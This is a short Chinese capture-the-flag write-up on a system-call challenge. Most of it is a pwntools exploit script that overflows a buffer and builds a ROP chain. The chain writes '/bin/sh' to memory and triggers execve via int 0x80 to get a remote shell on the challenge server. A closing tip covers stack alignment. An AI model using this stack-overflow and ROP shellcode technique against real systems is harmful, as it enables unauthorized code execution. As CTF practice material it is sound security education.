

考察系统调用


# exp


```python
from pwn import *

context.log_level='debug'

p=remote("9c294bac0396e68c1719ecce.tcp-ctf2.dasctf.com", 9999, ssl=True)
e=ELF('./d')

read_f=0x806d290
pop_eax=0x080b8016
ebx=0x080481c9
ecx=0x080de769
edx=0x0806ecda
exit_f=0x804E270
bss_addr=0x80e95c0
vul=0x804887D
ret=0x080481b2

payload=b'a'*0xC+p32(0)+p32(read_f)+p32(vul)+p32(0)+p32(bss_addr)+p32(0x10)
p.sendline(payload)
p.send(b'/bin/sh\x00')
# gdb.attach(p)

payload=b'a'*0xC+p32(0)+p32(ret)+p32(ret)+p32(pop_eax)+p32(11)
payload+=p32(ebx)+p32(bss_addr)
payload+=p32(ecx)+p32(0)+p32(edx)+p32(0)+p32(0x0806f42f)+p32(exit_f)
p.sendline(payload)

p.interactive()

```



这里有一点，就是本地可以打通但远程就不行，要在第二个payload那里加两个ret，把栈对齐一下就可以了，还有系统调用的时候别忘记加上 <font size=8 color=yellow>int 0x80！！！</font>
